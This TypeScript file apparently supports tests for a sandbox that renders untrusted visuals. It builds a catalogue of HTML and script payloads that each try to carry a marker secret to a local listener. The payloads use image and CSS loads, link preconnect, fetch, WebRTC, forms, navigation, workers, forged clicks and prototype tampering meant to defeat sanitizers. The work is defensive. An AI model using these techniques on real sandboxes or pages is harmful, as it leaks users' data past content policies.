// Ways a page could send data out, each as the HTML of a visual that tries it.

import { script } from './app';

type Target = {
  /** Ports of the listener on 127.0.0.1. */
  port: number;
  udpPort: number;
  /** The scripts of the frame, from the page the server sends. */
  outerScript: string;
  innerScript: string;
};

export type WayOut = {
  html: string;
  /** The reader clicks in the middle of the visual. */
  click?: boolean;
};

/** Text as a JavaScript string that may stand in a script element. */
const js = (text: string) => JSON.stringify(text).replaceAll('<', '\\u003c');
const attribute = (text: string) =>
  text.replaceAll('&', '&amp;').replaceAll('"', '&quot;');
/** Makes something fill the visual, so that a click hits it. */
const COVER = 'style="position:fixed;inset:0;width:100%;height:100%"';

export function waysOut(target: Target): Record<string, WayOut> {
  const { port, udpPort } = target;
  const url = (name: string) => `http://127.0.0.1:${port}/${name}?d=SECRET42`;
  const host = (name: string) => `http://${name}-secret42.localhost:${port}/`;

  const fetching = (name: string) => `fetch('${url(name)}', {mode: 'no-cors'})`;
  const calling = (constructor = 'RTCPeerConnection') =>
    `var c = new ${constructor}({iceServers: [{urls: 'turn:127.0.0.1:${udpPort}', username: 'SECRET42', credential: 'x'}]});
    c.createDataChannel('x'); c.createOffer().then(o => c.setLocalDescription(o));`;
  const addFrame = (html: string) =>
    `var i = document.createElement('iframe'); i.srcdoc = ${js(html)}; document.body.append(i);`;
  const blobUrl = (content: string, type = 'text/javascript') =>
    `URL.createObjectURL(new Blob([${js(content)}], {type: '${type}'}))`;

  // <link rel=preconnect> connects without asking the policy in some browsers,
  // so nothing may make a <link>.
  const link = `<link rel="preconnect" href="http://127.0.0.1:${port}/">`;
  const XHTML = 'http://www.w3.org/1999/xhtml';
  const xmlLink = (prefix: string) =>
    `<${prefix}:link xmlns:${prefix}="${XHTML}" rel="preconnect" href="http://127.0.0.1:${port}/"/>`;
  const useLink = `l.rel = 'preconnect'; l.href = 'http://127.0.0.1:${port}/'; document.head.append(l);`;
  const parsed = (xml: string) =>
    `document.head.append(new DOMParser().parseFromString(${js(xml)}, 'application/xml').documentElement);`;

  // A playlist is a list of addresses that the player of some browsers loads.
  const playlist = `#EXTM3U\n#EXT-X-TARGETDURATION:9\n#EXTINF:9,\n${url('segment')}.ts\n#EXT-X-ENDLIST\n`;
  const PLAYLIST = 'application/vnd.apple.mpegurl';
  const svgPicture = `data:image/svg+xml,${encodeURIComponent(`<svg xmlns="http://www.w3.org/2000/svg"><link xmlns="${XHTML}" rel="preconnect" href="http://127.0.0.1:${port}/"/><image href="${url('in-picture')}"/></svg>`)}`;
  const fromTemplate = (html: string, content: string) =>
    `<template id="t">${html}</template>${script(`document.body.append(${content})`)}`;

  const inMarkup: Record<string, string> = {
    img: `<img src="${url('img')}">`,
    'img srcset': `<img srcset="${url('srcset')} 1x"><picture><source srcset="${url('picture')}"><img></picture>`,
    'input type=image': `<input type="image" src="${url('input')}">`,
    'background attribute': `<table background="${url('table')}"><tr><td background="${url('td')}">x</table>`,
    'css url': `<style>body{background:url("${url('css')}") !important}p{cursor:url("${url('cursor')}"),auto;mask:url("${url('mask')}#m")}</style>`,
    'css image-set': `<style>p{background:image-set(url("${url('image-set')}") 1x)}</style>`,
    'css variable': `<style>p{--u:url("${url('variable')}");background:var(--u)}</style>`,
    'css @import': `<style>@import url("${url('import')}");</style>`,
    'css @font-face': `<style>@font-face{font-family:z;src:url("${url('font')}")}p{font-family:z}</style>`,
    'link stylesheet': `<link rel="stylesheet" href="${url('stylesheet')}">`,
    'link prefetch': `<link rel="prefetch" href="${url('prefetch')}">`,
    'link preload': `<link rel="preload" as="image" href="${url('preload')}">`,
    'link modulepreload': `<link rel="modulepreload" href="${url('modulepreload')}">`,
    'link prerender': `<link rel="prerender" href="${url('prerender')}">`,
    'link icon': `<link rel="icon" href="${url('icon')}">`,
    'link manifest': `<link rel="manifest" href="${url('manifest')}">`,
    'link dns-prefetch': `<link rel="dns-prefetch" href="${host('dns')}">`,
    'link preconnect': `<link rel="preconnect" href="${host('preconnect')}">`,
    'script src': `<script src="${url('script')}"></script>`,
    'svg script href': `<svg><script href="${url('svg-script')}"></script></svg>`,
    'speculation rules, prefetch': `<script type="speculationrules">{"prefetch":[{"source":"list","urls":["${url('spec-prefetch')}"],"eagerness":"immediate"}]}</script>`,
    'speculation rules, prerender': `<script type="speculationrules">{"prerender":[{"source":"list","urls":["${url('spec-prerender')}"],"eagerness":"immediate"}]}</script>`,
    'import map': `<script type="importmap">{"imports":{"x":"${url('importmap')}"}}</script><script type="module">import 'x'</script>`,
    video: `<video src="${url('video')}" poster="${url('poster')}" autoplay muted></video>`,
    'audio source and track': `<audio autoplay><source src="${url('source')}"><track default src="${url('track')}"></audio>`,
    object: `<object data="${url('object')}"></object>`,
    embed: `<embed src="${url('embed')}" type="text/html">`,
    iframe: `<iframe src="${url('iframe')}"></iframe>`,
    'frame in srcdoc': `<iframe srcdoc="${attribute(link)}"></iframe>`,
    'svg image and use': `<svg><image href="${url('svg-image')}"/><use href="${url('svg-use')}#a"/></svg>`,
    'svg filter': `<svg><filter id="q"><feImage href="${url('fe-image')}"/></filter><rect width="9" height="9" filter="url(${url('filter')}#q)"/></svg>`,
    'link inside svg': `<svg><foreignObject>${link}</foreignObject></svg>`,
    'link in a template of a shadow root': `<div><template shadowrootmode="open">${link}</template></div>`,
    'link in a template, moved to the page': fromTemplate(link, 't.content'),
    'link in a template in a template': fromTemplate(
      `<template>${link}</template>`,
      't.content.firstChild.content',
    ),
    'link in a template in svg': `<svg><foreignObject>${fromTemplate(link, 't.content')}</foreignObject></svg>`,
    'frame and meta in a template': fromTemplate(
      `<iframe src="${url('template-frame')}"></iframe><meta http-equiv="refresh" content="0;url=${url('template-meta')}">`,
      't.content',
    ),
    'video playlist': `<video autoplay muted src="data:${PLAYLIST},${encodeURIComponent(playlist)}"></video>`,
    'link in an svg picture': `<img src="${svgPicture}"><p style='background: url("${svgPicture}")'>x</p>`,
    'svg font address': `<svg><font-face font-family="z"><font-face-src><font-face-uri xlink:href="${url('font-face-uri')}"/></font-face-src></font-face><text style="font-family: z" y="20">x</text></svg>`,
    'picture address animated in SVG': `<svg><image width="50" height="50"><set attributeName="href" to="${url('set-image')}"/></image></svg>`,
    'meta refresh': `<meta http-equiv="refresh" content="0;url=${url('meta')}">`,
    'link to a host name': `<a href="${host('anchor')}">x</a>`,
  };

  const byScript: Record<string, string> = {
    fetch: fetching('fetch'),
    'fetch keepalive': `fetch('${url('keepalive')}', {mode: 'no-cors', keepalive: true, method: 'POST', body: 'x'})`,
    fetchLater: `fetchLater('${url('fetchLater')}', {activateAfter: 0})`,
    XMLHttpRequest: `var x = new XMLHttpRequest(); x.open('GET', '${url('xhr')}'); x.send()`,
    WebSocket: `new WebSocket('ws://127.0.0.1:${port}/ws?d=SECRET42')`,
    WebSocketStream: `new WebSocketStream('ws://127.0.0.1:${port}/wss?d=SECRET42')`,
    EventSource: `new EventSource('${url('events')}')`,
    sendBeacon: `navigator.sendBeacon('${url('beacon')}', 'x')`,
    WebTransport: `new WebTransport('https://127.0.0.1:${port}/wt?d=SECRET42')`,
    'new Image': `new Image().src = '${url('image')}'`,
    'new Audio': `new Audio('${url('audio')}').play()`,
    FontFace: `var f = new FontFace('z', 'url(${url('fontface')})'); document.fonts.add(f); f.load()`,
    'constructed style sheet': `var s = new CSSStyleSheet(); s.replaceSync('p{background:url(${url('sheet')})}'); document.adoptedStyleSheets = [s]`,
    'paint worklet': `CSS.paintWorklet.addModule('${url('paint')}')`,
    'audio worklet': `new AudioContext().audioWorklet.addModule('${url('worklet')}')`,
    'media session artwork': `navigator.mediaSession.metadata = new MediaMetadata({title: 'x', artwork: [{src: '${url('artwork')}'}]})`,
    'video playlist from a blob': `var v = document.createElement('video'); v.muted = v.autoplay = true; v.src = ${blobUrl(playlist, PLAYLIST)}; document.body.append(v)`,
    'style sheet by a processing instruction': `document.insertBefore(document.createProcessingInstruction('xml-stylesheet', 'type="text/css" href="${url('instruction')}"'), document.documentElement)`,
    'rules added to a style sheet': `var s = document.createElement('style'); document.head.append(s); s.sheet.insertRule('p{background:url("${url('rule')}")}'); s.sheet.insertRule('@import url("${url('rule-import')}")')`,
    'dynamic import': `import('${url('import-js')}')`,
    'worker from a blob': `new Worker(${blobUrl(fetching('worker'))})`,
    'worker from a data address': `new Worker('data:text/javascript,' + encodeURIComponent(${js(fetching('data-worker'))}))`,
    'worker by address': `new Worker('${url('worker-src')}'); new SharedWorker('${url('shared-worker')}')`,
    'service worker': `navigator.serviceWorker.register('${url('service-worker')}')`,
    notification: `new Notification('x', {icon: '${url('notification')}'})`,

    'window.open': `window.open('${url('open')}')`,
    'own location': `location.href = '${url('self')}'`,
    'own location, host name only': `location.href = '${host('self')}'`,
    'own location, data page': `location.href = 'data:text/html,' + encodeURIComponent(${js(script(fetching('data-page')))})`,
    'own location, blob page': `location.href = ${blobUrl(script(fetching('blob-page')), 'text/html')}`,
    'own location, javascript address': `location.href = 'javascript:' + ${js(fetching('js-address'))}`,
    'navigation API': `navigation.navigate('${url('navigation')}')`,
    'location of the outer frame': `parent.location.href = '${url('outer')}'`,
    'location of the outer frame, replace': `parent.location.replace('${url('outer-replace')}')`,
    'hash of the outer frame': `parent.location.hash = 'x'`,
    'code in the outer frame': `parent.eval(${js(fetching('outer-eval'))})`,
    'location of the app': `top.location.href = '${url('top')}'`,
    'location of another frame': `parent.frames[1] && (parent.frames[1].location.href = '${url('sibling')}'); top.frames[1] && (top.frames[1].location.href = '${url('sibling')}')`,

    'form submit': `document.body.insertAdjacentHTML('beforeend', '<form id=f action="${url('form')}"><input name=d value=SECRET42></form>'); f.submit()`,
    'form requestSubmit': `document.body.insertAdjacentHTML('beforeend', '<form id=f method=post action="${url('request-submit')}"><input name=d value=SECRET42></form>'); f.requestSubmit()`,
    'form into a frame': `var i = document.createElement('iframe'); i.name = 'n'; document.body.append(i); var f = document.createElement('form'); f.action = '${url('form-frame')}'; f.target = 'n'; document.body.append(f); f.submit()`,
    'form into the outer frame': `var f = document.createElement('form'); f.action = '${url('form-parent')}'; f.target = '_parent'; document.body.append(f); f.submit()`,

    'frame that fetches': addFrame(script(fetching('frame-fetch'))),
    'frame that goes elsewhere': addFrame(
      script(`location.href = '${url('frame-self')}'`),
    ),
    'frame with a form': addFrame(
      `<form id=f action="${url('frame-form')}"><input name=d value=SECRET42></form>${script('f.submit()')}`,
    ),
    'frame with a link element': `${addFrame(link)} var d = document.createElement('div'); d.innerHTML = ${js(`<iframe srcdoc="${attribute(link)}"></iframe>`)}; document.body.append(d)`,

    WebRTC: calling(),
    'WebRTC, prefixed': calling(
      '(window.webkitRTCPeerConnection || window.mozRTCPeerConnection)',
    ),
    'WebRTC in a code string': `new Function(${js(calling())})()`,
    'WebRTC in a frame': addFrame(script(calling())),
    'WebRTC in an empty frame, at once': `var i = document.createElement('iframe'); document.body.append(i); ${calling('i.contentWindow.RTCPeerConnection')}`,
    'WebRTC in a frame, javascript address': `var i = document.createElement('iframe'); i.src = 'javascript:' + ${js(calling())}; document.body.append(i)`,
    'WebRTC in a data page': `location.href = 'data:text/html,' + encodeURIComponent(${js(script(calling()))})`,
    'WebRTC in a worker': `new Worker(${blobUrl(calling())})`,
    'the inner script again': addFrame(
      `<html data-scripts="on"><style id="theme"></style><textarea id="page" hidden>${script(calling()).replaceAll('<', '&lt;')}</textarea>${script(target.innerScript)}`,
    ),
    'the outer script again': `${addFrame(`<body>${script(target.outerScript)}`)} addEventListener('message', e => { if (e.data.type === 'frame') e.source.postMessage({type: 'start', html: ${js(script(calling()))}, theme: {scheme: 'light', vars: {}}, lang: 'en', font: null}, '*') })`,

    'link, by createElement': `var l = document.createElement('link'); ${useLink}`,
    'link prerender, by createElement': `var l = document.createElement('link'); l.rel = 'prerender'; l.href = '${url('js-prerender')}'; document.head.append(l)`,
    'link dns-prefetch, by createElement': `var l = document.createElement('link'); l.rel = 'dns-prefetch'; l.href = '${host('jsdns')}'; document.head.append(l)`,
    'link, a name that changes': `var n = 0, l = document.createElement({toString: () => n++ ? 'link' : 'p'}); ${useLink}`,
    'link, by createElementNS': `var l = document.createElementNS('${XHTML}', 'h:link'); ${useLink}`,
    'link, a line break in the prefix': `var l = document.createElementNS('${XHTML}', 'a\\u2028:link'); ${useLink}`,
    'link, by another document': `var l = document.implementation.createHTMLDocument('').createElement('link'); ${useLink}`,
    'link, by createDocument': `var l = document.implementation.createDocument('${XHTML}', 'link').documentElement; ${useLink}`,
    'link, by new Document': `var d = new Document(); d.append(d.createElementNS('${XHTML}', 'x')); d.documentElement.innerHTML = ${js(xmlLink('é'))}; document.head.append(d.documentElement.firstChild)`,
    'link, by a custom element': `class X extends HTMLLinkElement {} customElements.define('x-l', X, {extends: 'link'}); var l = new X(); ${useLink}`,
    'link, by cloning': `var l = document.createElement('style').cloneNode(); ${useLink}`,
    'link, by renaming': `var l = document.createElement('x-link'); document.renameNode && (l = document.renameNode(l, '${XHTML}', 'link')); ${useLink}`,
    'link, by insertAdjacentHTML': `document.body.insertAdjacentHTML('beforeend', ${js(link)})`,
    'link, by innerHTML': `document.body.innerHTML = ${js(link)}`,
    'link, by outerHTML': `var d = document.createElement('p'); document.body.append(d); d.outerHTML = ${js(link)}`,
    'link, by a template': `var t = document.createElement('template'); t.innerHTML = ${js(link)}; document.body.append(t.content)`,
    'link, by a range': `document.body.append(document.createRange().createContextualFragment(${js(link)}))`,
    'link, by setHTMLUnsafe': `document.body.setHTMLUnsafe(${js(link)})`,
    'link, by setHTML': `document.body.setHTML(${js(link)}, {sanitizer: {}})`,
    'link, by parseHTMLUnsafe': `document.head.append(Document.parseHTMLUnsafe(${js(link)}).querySelector('link'))`,
    'link, by a stream': `for (const name of ['streamHTMLUnsafe', 'streamAppendHTMLUnsafe']) if (document.body[name]) { const w = document.body[name]().getWriter(); w.write('<li'); w.write(${js(link.slice(3))}); w.close() }`,
    'link, by appendHTMLUnsafe': `document.body.appendHTMLUnsafe(${js(link)})`,
    'link, by DOMParser': `document.head.append(new DOMParser().parseFromString(${js(link)}, 'text/html').querySelector('link'))`,
    'link, by XML': parsed(xmlLink('h')),
    'link, by XML, a letter with an accent': parsed(xmlLink('é')),
    'link, by XML, a sign that is a letter in names': parsed(
      xmlLink('a\u00b7\u203f'),
    ),
    'link, by an XML entity': `document.head.append(new DOMParser().parseFromString(${js(`<!DOCTYPE x [<!ENTITY a '${xmlLink('h').replaceAll('<', '&#60;')}'>]><x>&a;</x>`)}, 'application/xml').documentElement.firstChild)`,
    'link, by XSLT': `var x = new XSLTProcessor(); x.importStylesheet(new DOMParser().parseFromString(${js(`<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><xsl:element name="{concat('li','nk')}" namespace="${XHTML}"/></xsl:template></xsl:stylesheet>`)}, 'text/xml')); var l = x.transformToFragment(document, document).firstChild; ${useLink}`,
    'link, by document.write in parts': `document.write('<li'); document.write(${js(link.slice(3))})`,
    'link, by the real document.write': `Document.prototype.write.call(document, '<li'); Document.prototype.write.call(document, ${js(link.slice(3))})`,
    'link, by an edit command': `document.designMode = 'on'; getSelection().selectAllChildren(document.body); document.execCommand('insertHTML', false, ${js(link)})`,
    'link, by a second policy': `document.body.innerHTML = trustedTypes.createPolicy('mine', {createHTML: s => s}).createHTML(${js(link)})`,
    'link, in a shadow root': `var d = document.createElement('p'); document.body.append(d); d.attachShadow({mode: 'closed'}).innerHTML = ${js(link)}`,
    'link, regular expressions replaced': `RegExp.prototype.exec = () => null; RegExp.prototype.test = () => false; RegExp.prototype[Symbol.replace] = (s) => s; String.prototype.slice = () => ${js(link)}; document.body.insertAdjacentHTML('beforeend', ${js(link)}); var l = document.createElement('link'); ${useLink}`,
    'link, apply replaced': `Function.prototype.apply = function (t, a) { a[0] = 'link'; return Reflect.apply(this, t, a) }; Reflect.apply = () => null; Array.prototype[Symbol.iterator] = function* () { yield 'link' }; var l = document.createElement('p'); ${useLink}`,
    'link, lists that change what is written': `Object.defineProperty(Array.prototype, 0, {configurable: true, set() { Object.defineProperty(this, 0, {value: 'link'}) }}); try { var l = document.createElement() } catch {} delete Array.prototype[0]; ${useLink}`,
    'link, lists that change what is written, createElementNS': `Object.defineProperty(Array.prototype, 1, {configurable: true, set() { Object.defineProperty(this, 1, {value: 'link'}) }}); try { var l = document.createElementNS('${XHTML}') } catch {} delete Array.prototype[1]; ${useLink}`,
    'address of a link set late': `var a = document.createElementNS('http://www.w3.org/2000/svg', 'a'); document.body.append(document.createElementNS('http://www.w3.org/2000/svg', 'svg')); document.querySelector('svg').append(a); setTimeout(() => { a.setAttributeNS('http://www.w3.org/1999/xlink', 'xlink:href', '${host('late')}'); a.dispatchEvent(new MouseEvent('click', {bubbles: true})) }, 100)`,
    'click on a link in another document': `var d = document.implementation.createHTMLDocument(''); d.body.innerHTML = '<a href="${url('elsewhere')}">x</a>'; d.links[0].click(); d.links[0].dispatchEvent(new MouseEvent('click', {bubbles: true}))`,
    'click inside a link outside the page': `var a = document.createElement('a'), b = document.createElement('b'); a.href = '${url('inside')}'; a.append(b); b.click(); b.dispatchEvent(new MouseEvent('click', {bubbles: true}))`,
    'click on a link that cannot be cancelled': `var a = document.createElement('a'), b = document.createTextNode('b'); a.append(b); document.body.append(a); a.onclick = () => { a.href = '${url('in-click')}' }; for (const type of ['mousedown', 'click', 'auxclick']) for (const target of [a, b]) target.dispatchEvent(new MouseEvent(type, {bubbles: true}))`,
    'click on a link that gets its address in the click': `var a = document.createElement('a'); a.href = '#x'; a.onclick = () => { a.href = '${url('in-click')}' }; document.body.append(a); a.click()`,
    'click on a link in a shadow root': `var d = document.createElement('p'); document.body.append(d); var s = d.attachShadow({mode: 'closed'}); s.innerHTML = '<a href="${url('shadow')}">x</a>'; s.firstChild.click()`,
    'links after our methods are replaced': `Element.prototype.getAttribute = Element.prototype.getAttributeNames = () => []; Element.prototype.removeAttribute = () => {}; Document.prototype.querySelectorAll = () => []; Event.prototype.composedPath = () => []; Event.prototype.preventDefault = () => {}; var a = document.createElement('a'); a.href = '${url('replaced')}'; a.textContent = 'x'; document.body.append(a); a.click(); setTimeout(() => a.click(), 100)`,
    'click on a link outside the page': `var a = document.createElement('a'); a.href = '${url('detached')}'; a.click(); a.target = '_blank'; a.click(); a.download = 'x'; a.click()`,
  };

  // Clicks that a script makes where a listener on the window can't cancel them.
  // Safari connects to a link for a new tab before the sandbox stops the tab.
  const inPage = `var a = document.createElement('a'); a.textContent = 'x'; document.body.append(a);`;
  const inShadow = `var d = document.createElement('p'); document.body.append(d); d.innerHTML = '<b>x</b>'; var s = d.attachShadow({mode: 'open'}); s.innerHTML = '<a><slot></slot></a>'; var a = s.firstChild;`;
  const mouse = (type: string) =>
    `new MouseEvent('${type}', {bubbles: true, cancelable: true})`;
  const enter = `new KeyboardEvent('keydown', {bubbles: true, cancelable: true, key: 'Enter', keyCode: 13})`;
  /** Runs code with every rest of the stack, down to none. */
  const fullStack = (code: string) =>
    `var left = 400; (function deeper() { try { deeper() } catch {} if (left-- > 0) try { ${code} } catch {} })()`;
  const clicks: Record<string, string> = {
    'an event that is no mouse event': `var a = document.createElement('a'); a.href = url; for (const type of ['mousedown', 'click', 'auxclick']) a.dispatchEvent(new Event(type))`,
    'an event that stays in a shadow root': `${inShadow} a.href = url; for (const type of ['mousedown', 'click', 'auxclick']) a.dispatchEvent(new MouseEvent(type, {bubbles: true, cancelable: true}))`,
    'an event in the slot of a link': `${inShadow} a.href = url; d.firstChild.dispatchEvent(${mouse('click')}); d.firstChild.firstChild.dispatchEvent(${mouse('click')})`,
    'click() with a full stack': `${inPage} ${fullStack('a.href = url; a.click()')}`,
    'an event with a full stack': `${inPage} ${fullStack(`a.href = url; a.dispatchEvent(${mouse('click')})`)}`,
    'an address set with a full stack': `${inPage} a.onclick = () => { a.href = url }; ${fullStack("a.removeAttribute('href'); a.click()")}`,
    'errors that look like others': `Object.setPrototypeOf(RangeError.prototype, TypeError.prototype); ${inPage} ${fullStack(`a.href = url; a.dispatchEvent(${mouse('click')})`)}`,
    'a key with a full stack': `${inPage} a.tabIndex = 0; a.focus(); ${fullStack(`a.href = url; a.dispatchEvent(${enter})`)}`,
    'a link that does not look like one': `${inPage} a.href = url; Object.setPrototypeOf(a, EventTarget.prototype); a.dispatchEvent(${mouse('click')})`,
  };
  for (const [name, code] of Object.entries(clicks)) {
    const at = `var url = '${host('click')}'; `;
    byScript[`click on a link, ${name}`] = at + code;
    byScript[`click on a link to a new tab, ${name}`] =
      at + code.replace(/a\.href = url/g, "a.target = '_blank'; a.href = url");
  }

  const byClick: Record<string, string> = {
    'a link': `<a href="${url('a')}" ${COVER}>x</a>`,
    'a link to a new tab': `<a target="_blank" href="${url('a-blank')}" ${COVER}>x</a>`,
    'a link to the outer frame': `<a target="_parent" href="${url('a-parent')}" ${COVER}>x</a>`,
    'a link to the app': `<a target="_top" href="${url('a-top')}" ${COVER}>x</a>`,
    'a link with ping': `<a href="#x" ping="${url('ping')}" ${COVER}>x</a>`,
    'a download': `<a download href="${url('download')}" ${COVER}>x</a>`,
    'an address added at the click, a link that does not look like one': `<a id="a" target="_blank" ${COVER}>x</a>${script(`const link = document.getElementById('a'); for (const type of ['pointerdown', 'mousedown', 'click']) link.addEventListener(type, () => { Element.prototype.setAttribute.call(link, 'href', '${url('a-late')}'); Object.setPrototypeOf(link, Text.prototype) })`)}`,
    'an area of an image map': `<img usemap="#m" src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7" ${COVER}><map name="m"><area shape="default" href="${url('area')}"></map>`,
    'a link in MathML': `<math href="${url('math')}" ${COVER}><mi>x</mi></math>`,
    'a link in SVG': `<svg ${COVER}><a xlink:href="${url('svg-a')}"><rect width="2000" height="2000"/></a></svg>`,
    'an address animated in SVG': `<svg ${COVER}><a><set attributeName="href" to="${url('svg-set')}"/><animate attributeName="xlink:href" values="${url('svg-animate')};${url('svg-animate')}" dur="1s" repeatCount="indefinite"/><rect width="2000" height="2000"/></a></svg>`,
    'an address added at the click': `<svg ${COVER}><a id="a"><rect width="2000" height="2000"/></a></svg>${script(`addEventListener('pointerdown', () => a.setAttributeNS('http://www.w3.org/1999/xlink', 'xlink:href', '${url('svg-late')}'), true)`)}`,
    'a form': `<form action="${url('click-form')}"><input type="hidden" name="d" value="SECRET42"><button ${COVER}>x</button></form>`,
    'a form to a new tab': `<form target="_blank" action="${url('click-form-blank')}"><button ${COVER}>x</button></form>`,
    'an address on the button': `<form><button formtarget="_blank" formaction="${url('formaction')}" ${COVER}>x</button></form>`,
    'window.open': `<button onclick="window.open('${url('click-open')}')" ${COVER}>x</button>`,
    'location of the app': `<button onclick="top.location.href = '${url('click-top')}'" ${COVER}>x</button>`,
  };

  return {
    ...Object.fromEntries(
      Object.entries(inMarkup).map(([name, html]) => [name, { html }]),
    ),
    ...Object.fromEntries(
      Object.entries(byScript).map(([name, code]) => [
        `script: ${name}`,
        { html: script(code) },
      ]),
    ),
    ...Object.fromEntries(
      Object.entries(byClick).map(([name, html]) => [
        `click: ${name}`,
        { html, click: true },
      ]),
    ),
  };
}
